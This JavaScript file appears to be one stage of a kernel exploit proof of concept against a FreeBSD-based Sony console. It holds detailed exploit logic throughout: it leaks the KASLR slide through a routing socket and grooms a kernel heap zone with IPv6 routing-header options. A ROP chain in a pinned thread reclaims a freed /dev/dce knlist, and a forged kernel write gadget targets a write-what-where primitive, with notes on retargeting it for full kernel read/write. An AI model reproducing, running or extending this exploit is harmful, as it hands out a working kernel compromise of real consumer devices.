// F7 STAGE-10: magazine-POP reclaim vs Sony's randomized per-CPU 256 cache (agents E+F, 14.22 alloc
// disasm). ROOT CAUSE of stage 4-9's 40/40 benign fires: the magazine-serve path in uma_zalloc_arg
// (0x806446e0) is entered ONLY when (allocbucket empty) AND (magazine count >= watermark 11); a random-pop
// then returns O. Stages 4-9 NEVER raised the magazine to >=11 with O resident on the freeing CPU (freeing
// only O leaves count = S+1, S low), so the serve path was never entered -> P ~ 0. The magazine check
// PRECEDES the depot/import slow path (0x80644880), so draining the allocbucket does NOT force an import
// first: window confirmed, depot-independent.
//
// FIX (this stage), all on ONE core (child), NO alloc between close and the fill burst:
//   SETUP (before close): N_SOCK AF_INET6 socks, each setsockopt(IPV6_RTHDR,152) -> installs the 0xd0
//     pktopts container (ip6 ctloutput 0x80841110 line 12/15, SAME 256 zone) + a 152 body. Containers now
//     pre-created so every later setsockopt's unconditional 0xd0 alloc is TRANSIENT (alloc->free, line 22),
//     never a permanent bare consumer of O. Doubles as normalize (drains magazine toward <=10).
//   close(/dev/dce) -> uma_zfree(O) inline, same CPU -> O pushed to this core's magazine (count S+1).
//   FILL burst (NO intervening alloc): setsockopt(IPV6_RTHDR,NULL,0) on N_FILL socks -> ip6_setpktopt frees
//     each old 152 body (0x808419e0 case 0x33, param_3==0) -> pushes N_FILL bodies onto the magazine,
//     raising count toward [11,15] with O resident. Keep <=15 (a 16th push into a full magazine random-drains
//     4 to the allocbucket (O still same-CPU, still armed on LIFO) or, worst, flushes to depot = O lost).
//   DRAW burst: setsockopt(IPV6_RTHDR,152,sbuf) on all N_SOCK (content-armed) -> drains the allocbucket LIFO
//     (harmless) then hits the magazine-serve burst (random pops 15->10). A pop returning O reclaims it as a
//     LIVE forged RTHDR option (kl_lock@+0x38, kl_lockarg@+0x58, value@+0x88 verbatim). Every alloc is
//     content-armed so O is armed on ANY path that returns it.
// Main then fires EV_DELETE on the planted survivor -> knote_drop -> knlist_remove -> kl_lock(kl_lockarg).
// SMAP off -> kl_lockarg points at our userland arm buffer -> gadget does *T = MARKER. Attribution: read T in
// JS, no kernel read. WRITE CONFIRMED iff T==MARKER. Probabilistic (~1/3 per primed draw) AND composes with
// the ~40% plant-race; BANK MANY RUNS. No crash on a miss (fire reads O's original benign knlist). Never
// reopen /dev/dce. Build-time asserts throw STAGE_STOP (safe) on layout drift. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_THR_NEW = 0x1c7, SYS_THR_EXIT = 0x1af, SYS_CPUSET_SETAFFINITY = 0x1e8;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const AF_INET6_ = 28, SOCK_DGRAM_ = 2, LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4, CHILD_CORE = 5;
// STAGE-13 (contention-tight capture): shrink to 24 socks, FILL frees ALL their bodies (raise magazine +
// overflow-seed allocbucket), then DRAW re-arms all 24 body-less socks as a TIGHT back-to-back capture burst
// (each = 0xd0 transient + 152 alloc, NO old-body free interleaved) to minimize foreign-alloc windows that
// steal O. Fewer ops = tighter sweep capture (the one lever vs the busy 256 zone's contention, per agent H).
const N_KEYS = 24, N_SOCK = 48, N_FILL = 7, CHILD_DONE = 0xd0c3;  // WATERMARK FIX (2026-12-05): the 254/256 malloc zone is in the <=0x800 band -> cap 8 / watermark 6 (table 0x81d01f78, empirically confirmed on S1's 0x1d8 zone). Prior N_FILL=13 OVERFLOWED cap 8 -> flushed the magazine (with O) to the depot every run (T=0x0). Free O + N_FILL=7 = 8 items => magazine at cap, >= wm 6, served without flush, O random-popped by DRAW.
// --- per-boot KASLR (VERIFIED vs F12 each run; update only on reboot) ---
const SLIDE = 0x5b600000n; // this boot (pid 223, F12-verified: KBASE slide=0x5b600000 base=0xffffffffdb810000 aligned=1; self-checks + refuses on mismatch)
const WRITE_STUB = 0xffffffff804699e0n + SLIDE;   // CFI-valid jump-thunk -> write gadget 0x806377a0 (idx 0x710)
const MARKER = 0x00212144454e5750n;               // "PWNED!!\0" little-endian
const GUARD_UNSLID = 0xffffffff83b5c310n;         // &__stack_chk_guard (F12 anchor)
// AF_INET6, SOCK_DGRAM, SOL_SOCKET, O_RDWR from core.js.

// child-ROP phase entry sizes (bytes) — asserted at emit time
const PIN = 104, SETUP_ENT = 248, CLOSE = 40, SS_ENT = 104;  // SS_ENT = a bare setsockopt entry (13 emits)

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // userland write target T + arm buffer (SMAP off: kl_lockarg -> arm; gadget does *(T)=MARKER)
  const target = malloc(16); write64(target + 0, 0n); write64(target + 8, 0n);
  const T_TARGET = BigInt(target);
  const arm = malloc(0x98);
  for (let i = 0; i < 0x98; i += 8) write64(arm + i, 0n);
  write64(arm + 0x00, T_TARGET - 0x10n);   // gadget: rax=*(rdi); *(rax+0x10)=V => rax=T-0x10
  write64(arm + 0x18, BigInt(arm));         // rcx=*(rdi+0x18) (intermediate ptr)
  write64(arm + 0x88, MARKER);              // rcx=*(rcx+0x88)=V

  // forged knlist reclaim body (152B): kl_lock/unlock = write-stub, kl_lockarg = arm
  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);     // ip6r_len=0x12, segleft=9 (=len/2, REQUIRED or EINVAL)
  write64(sbuf + 0x30, 0n);                         // SLIST head
  write64(sbuf + 0x38, WRITE_STUB);                 // kl_lock
  write64(sbuf + 0x40, WRITE_STUB);                 // kl_unlock (CFI-valid; idempotent)
  write64(sbuf + 0x58, BigInt(arm));                // kl_lockarg = rdi
  write32(sbuf + 0x60, 0);                          // autodestroy
  const scratch8 = malloc(8); write64(scratch8, 0n);  // throwaway store target for i>=N_FILL

  // kevent add/delete templates (ident = (SEL<<48)|key ; filter -13)
  const kadd = [], kdel = [];
  for (let k = 0; k < N_KEYS; k++) {
    const ident = (BigInt(SEL) << 48n) | BigInt(k + 1);
    const a = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(a + i, 0n);
    write64(a + 0x00, ident); write16(a + 0x08, DCE_FILTER); write16(a + 0x0a, EV_ADD);
    const d = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(d + i, 0n);
    write64(d + 0x00, ident); write16(d + 0x08, DCE_FILTER); write16(d + 0x0a, EV_DELETE);
    kadd.push(a); kdel.push(d);
  }

  // RTM_GET leak message (slide verify)
  const d0 = RTM_HDR, g = d0 + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d0, 0x10); write8(msg + d0 + 1, 2); write32(msg + d0 + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, 28);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);
  const tsw = malloc(0x10); write64(tsw, 0n); write64(tsw + 8, 60000000n);  // 60ms fire-wait: child SETUP is large
  const tspb = malloc(0x10); write64(tspb, 0n); write64(tspb + 8, 170000n); // PREBURST: lowered 220000->170000 (2026-12-05) because N_FILL 13->7 shortened the child ROP so close(O) now happens EARLIER; last run EV_ADD_ok=0/24 (burst too late). TUNE: raise if EV_ADD_ok=24/24, lower if =0.

  // ---- child ROP buffers ----
  const child_rop = malloc(0xc800), child_stack = malloc(0x100), child_tls = malloc(0x100);
  for (let i = 0; i < 0x100; i += 8) write64(child_tls + i, 0n);
  const cmark = malloc(8); write64(cmark, 0n);
  const child_mask = malloc(CPUSET_SIZE); write64(child_mask, 0n); write64(child_mask + 8, 0n);
  write8(child_mask + (CHILD_CORE >> 3), 1 << (CHILD_CORE & 7));
  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));
  const thr_param = malloc(0x68); for (let i = 0; i < 0x68; i += 8) write64(thr_param + i, 0n);

  // phase bases (fixed stride -> patch rdi immediates by address).
  // ORDER (stage-12): SETUP(arm 61) -> close(O) -> FILL -> DRAW. O is created AND freed AFTER every ARM
  // alloc, so ARM provably cannot pop/consume O (the stage-10b worry). Containers pre-installed in SETUP, so
  // DRAW's 0xd0 allocs are transient, and there is NO alloc between close and FILL. SETUP delays close past
  // thr_new, so main must DELAY its EV_ADD burst (PREBURST nanosleep) to straddle this later close.
  const baseSETUP = child_rop + PIN;
  const baseFILL = baseSETUP + N_SOCK * SETUP_ENT;
  const baseClose = baseFILL + N_FILL * SS_ENT;
  const baseDRAW = baseClose + CLOSE;
  const rdiOff = 3 * 8;                 // in a bare setsockopt entry, rdi imm is the 4th emit
  const setupRdiOff = 21 * 8;           // in a SETUP entry, the setsockopt rdi imm is emit index 21

  let p = child_rop; const emit = (v) => { write64(p, v); p += 8; };
  const close_fd_slot = [];

  // pin child to CHILD_CORE
  emit(t.pop_rax); emit(SYS_CPUSET_SETAFFINITY); emit(t.pop_rdi); emit(CPU_LEVEL_WHICH);
  emit(t.pop_rsi); emit(CPU_WHICH_TID); emit(t.pop_rdx); emit(-1); emit(t.pop_rcx); emit(CPUSET_SIZE);
  emit(t.pop_r8); emit(child_mask); emit(t.syscall_wrapper);
  if (p !== baseSETUP) throw new Error('STAGE_STOP LAYOUT_PIN|' + (p - child_rop));

  // ARM (before close): socket + (store fd to FILL slot, DRAW slot, this entry's setsockopt rdi) +
  // setsockopt(RTHDR,152). O does not exist yet, so ARM cannot touch it.
  for (let i = 0; i < N_SOCK; i++) {
    const eStart = p;
    const fillSlot = (i < N_FILL) ? (baseFILL + i * SS_ENT + rdiOff) : scratch8;
    const drawSlot = baseDRAW + i * SS_ENT + rdiOff;
    const setupRdi = eStart + setupRdiOff;
    emit(t.pop_rax); emit(SYS_SOCKET); emit(t.pop_rdi); emit(AF_INET6_); emit(t.pop_rsi); emit(SOCK_DGRAM_); emit(t.pop_rdx); emit(0); emit(t.syscall_wrapper);
    // rax = fd now; store into FILL slot, DRAW slot, SETUP rdi (none clobber rax)
    emit(t.pop_rdi); emit(fillSlot); emit(t.store_rax);
    emit(t.pop_rdi); emit(drawSlot); emit(t.store_rax);
    emit(t.pop_rdi); emit(setupRdi); emit(t.store_rax);
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0 /*fd patched*/); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eStart + SETUP_ENT) throw new Error('STAGE_STOP LAYOUT_SETUP|' + i + '|' + (p - eStart));
  }
  if (p !== baseFILL) throw new Error('STAGE_STOP LAYOUT_FILL|' + (p - child_rop));

  // LIFO PRIME (before close): free the RTHDR body on first N_FILL sockets -> they become body-less (0xd0
  // container kept). These freed 152-bodies land in the per-CPU 256 free bucket; O (freed next, by close)
  // lands ON TOP of them. DRAW's first clean body-only alloc then pops the LIFO top = O.
  for (let i = 0; i < N_FILL; i++) {
    const eStart = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0 /*fd patched*/); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(0); emit(t.pop_r8); emit(0); emit(t.syscall_wrapper);
    if (p !== eStart + SS_ENT) throw new Error('STAGE_STOP LAYOUT_FILLENT|' + i);
  }
  if (p !== baseClose) throw new Error('STAGE_STOP LAYOUT_CLOSE|' + (p - child_rop));

  // close(/dev/dce) -> free O (rdi patched by main open store_abs) -> O on LIFO top of the 256 free bucket.
  // Races main's (delayed) EV_ADD burst for the dangle. NO alloc between close and DRAW = tight LIFO window.
  emit(t.pop_rax); emit(SYS_CLOSE); emit(t.pop_rdi); close_fd_slot.push(p); emit(0); emit(t.syscall_wrapper);
  if (p !== baseDRAW) throw new Error('STAGE_STOP LAYOUT_DRAW|' + (p - child_rop));

  // DRAW: content-armed setsockopt(RTHDR,152,sbuf). Socket 0 (body-less) allocs ONLY the 152 body -> pops
  for (let i = 0; i < N_SOCK; i++) {
    const eStart = p;
    emit(t.pop_rax); emit(SYS_SETSOCKOPT); emit(t.pop_rdi); emit(0 /*fd patched*/); emit(t.pop_rsi); emit(LVL_IPV6); emit(t.pop_rdx); emit(OPT_RTHDR); emit(t.pop_rcx); emit(sbuf); emit(t.pop_r8); emit(152); emit(t.syscall_wrapper);
    if (p !== eStart + SS_ENT) throw new Error('STAGE_STOP LAYOUT_DRAWENT|' + i);
  }

  // mark done + thr_exit
  emit(t.pop_rdi); emit(cmark); emit(t.pop_rax); emit(CHILD_DONE); emit(t.store_rax);
  emit(t.pop_rax); emit(SYS_THR_EXIT); emit(t.pop_rdi); emit(0); emit(t.syscall_wrapper);
  if (p - child_rop > 0xc800) throw new Error('STAGE_STOP CHILD_ROP_OVERFLOW|' + (p - child_rop));

  write64(child_stack + 0xe8, child_rop);
  write64(thr_param + 0x00, t.pop_rsp); write64(thr_param + 0x10, child_stack);
  write64(thr_param + 0x18, 0xf0); write64(thr_param + 0x20, child_tls); write64(thr_param + 0x28, 0x100);

  // ---- main call sequence ----
  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  re(fsock); re(fopt); re(fwr); re(fnap); const s_frd = re(frd);

  re(poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]));

  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]); op.store_abs = close_fd_slot;
  const kq = poc_syscall(SYS_KQUEUE, []);
  const spawn = poc_syscall(SYS_THR_NEW, [thr_param, 0x68]);
  const s_op = re(op); const s_kq = re(kq); const s_spawn = re(spawn);

  re(poc_syscall(SYS_NANOSLEEP, [tspb, 0]));  // let child finish SETUP(61) and reach close() before we burst

  const kqfwd = [];
  let s_race0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kadd[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = re(c); if (k === 0) s_race0 = s; }

  re(poc_syscall(SYS_NANOSLEEP, [tsw, 0]));

  let s_fire0 = 0;
  for (let k = 0; k < N_KEYS; k++) { const c = poc_syscall(SYS_KEVENT, [0, kdel[k], 1, 0, 0, 0]); kqfwd.push({ to: c, arg: 0 }); const s = re(c); if (k === 0) s_fire0 = s; }
  kq.forward = kqfwd;

  st = {
    backing, cmark_off: cmark - backing, reply_off: reply - backing, target_off: target - backing, T: T_TARGET,
    frd: s_frd, op: s_op, kq: s_kq, spawn: s_spawn, race0: s_race0, fire0: s_fire0,
    child_bytes: p - child_rop,
  };
  return seq;
}

function poc_main() {
  if (!st) { beacon('F7S13', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };
  const cmk = stage_view.getUint32(st.cmark_off, true) >>> 0;

  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?', stale = false;
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    stale = leaked !== SLIDE;
    slideOK = stale ? `MISMATCH leaked=0x${leaked.toString(16)} -> DO NOT TRUST` : `OK(0x${SLIDE.toString(16)})`;
  }
  const tgt = q(st.target_off);
  let addHits = 0; for (let k = 0; k < N_KEYS; k++) if (slot(st.race0 + k) === 0) addHits++;
  let fireHits = 0; for (let k = 0; k < N_KEYS; k++) if (slot(st.fire0 + k) === 0) fireHits++;
  beacon('F7S13', `open=${slot(st.op)} kq=${slot(st.kq)} thr_new=${slot(st.spawn)} child_done=${cmk === CHILD_DONE ? 1 : 0} slide=${slideOK} child_bytes=0x${st.child_bytes.toString(16)}`);
  flush_beacons();
  beacon('F7S13', `EV_ADD_ok=${addHits}/${N_KEYS} EV_DELETE_ok(fired)=${fireHits}/${N_KEYS} N_SOCK=${N_SOCK} N_FILL=${N_FILL} target_post=0x${tgt.toString(16)} T=0x${st.T.toString(16)}`);
  flush_beacons();

  let v;
  if (stale) v = 'SLIDE stale (reboot?) — forged VAs invalid; update SLIDE. Did NOT trust this run.';
  else if (tgt === MARKER) v = `WRITE CONFIRMED (magazine-POP reclaim): userland T got MARKER via the kernel gadget. dce dangling-knlist UAF => controlled write-what-where on 14.00, Sony randomized magazine DEFEATED. fireHits=${fireHits}. Retarget T to a kernel VA for full R/W; linchpin dissolved.`;
  else if (fireHits > 0) v = `survivor fired (${fireHits}) but T unchanged (0x${tgt.toString(16)}); child_done=${cmk === CHILD_DONE ? 1 : 0}. Draw missed O this run (random magazine). RE-RUN — reclaim is ~1/3 per primed draw and composes with the plant. If misses persist, tune N_FILL (magazine fill: raise to reach watermark, lower if depot-flush suspected) and re-check EV_ADD_ok band. No crash = safe.`;
  else v = `no survivor (EV_DELETE_ok=0; EV_ADD_ok=${addHits}, child_done=${cmk === CHILD_DONE ? 1 : 0}). Plant window not hit — re-run (survivors appear when EV_ADD_ok<${N_KEYS}). No crash = safe.`;
  beacon('F7S13', `VERDICT ${v}`);
  flush_beacons();

  // --- bounded LIFO self-loop: accumulate landing rate over N_LOOP auto-reloads, then stop & report ---
  try {
    const N_LOOP = 15;
    let n = parseInt(localStorage.getItem('lifo_n') || '0', 10) || 0;
    let hits = parseInt(localStorage.getItem('lifo_hits') || '0', 10) || 0;
    let fires = parseInt(localStorage.getItem('lifo_fires') || '0', 10) || 0;
    if (!stale) { n++; if (tgt === MARKER) hits++; if (fireHits > 0) fires++; }
    localStorage.setItem('lifo_n', String(n)); localStorage.setItem('lifo_hits', String(hits)); localStorage.setItem('lifo_fires', String(fires));
    beacon('LIFO_RATE', `trial=${n}/${N_LOOP} MARKER_hits=${hits} fired=${fires} this=${tgt === MARKER ? 'HIT' : 'miss'} slide=${stale ? 'STALE-STOP' : 'ok'}`);
    flush_beacons();
    if (!stale && n < N_LOOP) { setTimeout(() => location.reload(), 1200); }
    else {
      localStorage.removeItem('lifo_n'); localStorage.removeItem('lifo_hits'); localStorage.removeItem('lifo_fires');
      beacon('LIFO_RATE', `DONE ${hits}/${n} MARKER landings (${fires}/${n} fired). LIFO reclaim ${hits > 0 ? 'LANDS -> cap-62 next' : 'WALLED (0 landings)'}.`);
      flush_beacons();
    }
  } catch (e) { beacon('LIFO_RATE', 'loop err ' + String((e && e.message) || e).slice(0, 80)); flush_beacons(); }
}
